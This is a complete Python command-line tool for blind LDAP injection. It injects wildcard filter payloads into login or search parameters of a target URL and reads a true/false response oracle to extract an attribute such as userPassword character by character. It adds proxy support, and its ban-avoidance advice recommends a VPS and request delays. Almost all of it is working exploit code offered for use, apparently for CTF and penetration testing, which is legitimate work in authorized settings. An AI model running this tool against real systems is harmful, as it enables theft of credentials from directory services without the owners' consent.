#!/usr/bin/env python3
"""Blind LDAP-injection extractor — read an attribute value char-by-char via a boolean oracle.

Wildcard mode (default): injects  *)(<attr>=<known><guess>*  and keeps the char that returns TRUE,
extending the prefix until no char matches (value complete).

Usage:
  ldap_blind_dump.py -u https://host/login.php -m POST \
     --login-param login --pass-param password \
     --attr userPassword --filter-prefix "sn=administrator" \
     --true "OK" [--false "KO"] [--proxy ...] [--delay 0.3] [--max 64]

  # GET/search example:
  ldap_blind_dump.py -u "http://ctf.web?action=dir&search=FUZZ" -m GET-INLINE \
     --attr password --known-prefix "admin" --true "TRUE CONDITION"

Modes:
  -m POST | GET        : payload goes in --login-param (POST body or query)
  -m GET-INLINE        : the URL contains FUZZ; the whole injected search string replaces FUZZ
Provide --true or --false to read the oracle. Heavy runs -> VPS, use --delay to avoid bans.
"""
import argparse, sys, time, string, urllib.request, urllib.parse, urllib.error

ALPHABET = string.ascii_letters + string.digits + '_@{}-/()!"$%=^[]:;'

def fetch(url, method, data, proxy, timeout=15):
    handler = urllib.request.ProxyHandler({"http": proxy, "https": proxy}) if proxy else urllib.request.ProxyHandler({})
    opener = urllib.request.build_opener(handler)
    try:
        if method == "GET-INLINE":
            req = urllib.request.Request(url)
        elif method.upper() == "GET":
            req = urllib.request.Request(url + ("&" if "?" in url else "?") + urllib.parse.urlencode(data))
        else:
            req = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode(), method="POST")
        return opener.open(req, timeout=timeout).read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")
    except Exception as e:
        print(f"[!] {e}", file=sys.stderr); return ""

def is_true(text, true_s, false_s):
    if true_s is not None:  return true_s in text
    if false_s is not None: return false_s not in text
    return False

def build(a, guess_value):
    """Return (url, data) for a given full guessed value fragment."""
    if a.filter_prefix:                      # *)(prefix)(attr=<value>*
        payload = f"*)({a.filter_prefix})({a.attr}={guess_value}*"
    else:                                     # <known>*)(attr=<value>*  or plain search style
        payload = f"{a.known_prefix}*)({a.attr}={guess_value}"
        if a.wildcard: payload += "*"
    if a.method == "GET-INLINE":
        return a.url.replace("FUZZ", urllib.parse.quote(payload, safe="")), None
    return a.url, {a.login_param: payload, a.pass_param: a.pass_value}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("-m", "--method", default="POST", choices=["POST", "GET", "GET-INLINE"])
    ap.add_argument("--attr", required=True, help="attribute to extract, e.g. userPassword")
    ap.add_argument("--filter-prefix", default=None, help="e.g. sn=administrator (anchors the record)")
    ap.add_argument("--known-prefix", default="admin", help="used when --filter-prefix is absent")
    ap.add_argument("--login-param", default="login")
    ap.add_argument("--pass-param", default="password")
    ap.add_argument("--pass-value", default="bla")
    ap.add_argument("--true", dest="true_s", default=None)
    ap.add_argument("--false", dest="false_s", default=None)
    ap.add_argument("--no-wildcard", dest="wildcard", action="store_false",
                    help="don't append * (for endpoints where the trailing * is added server-side)")
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--delay", type=float, default=0.0)
    ap.add_argument("--max", type=int, default=64, help="max value length")
    a = ap.parse_args()
    if a.true_s is None and a.false_s is None:
        ap.error("provide --true or --false")

    value = ""
    for _ in range(a.max):
        found_char = None
        for ch in ALPHABET:
            url, data = build(a, value + ch)
            text = fetch(url, a.method, data, a.proxy)
            if is_true(text, a.true_s, a.false_s):
                found_char = ch; break
            if a.delay: time.sleep(a.delay)
        if found_char is None:
            break                              # no char extended the prefix -> done
        value += found_char
        sys.stdout.write(f"\r[+] {a.attr} = {value}"); sys.stdout.flush()
    print(f"\n[=] extracted {a.attr}: {value!r}")

if __name__ == "__main__":
    main()
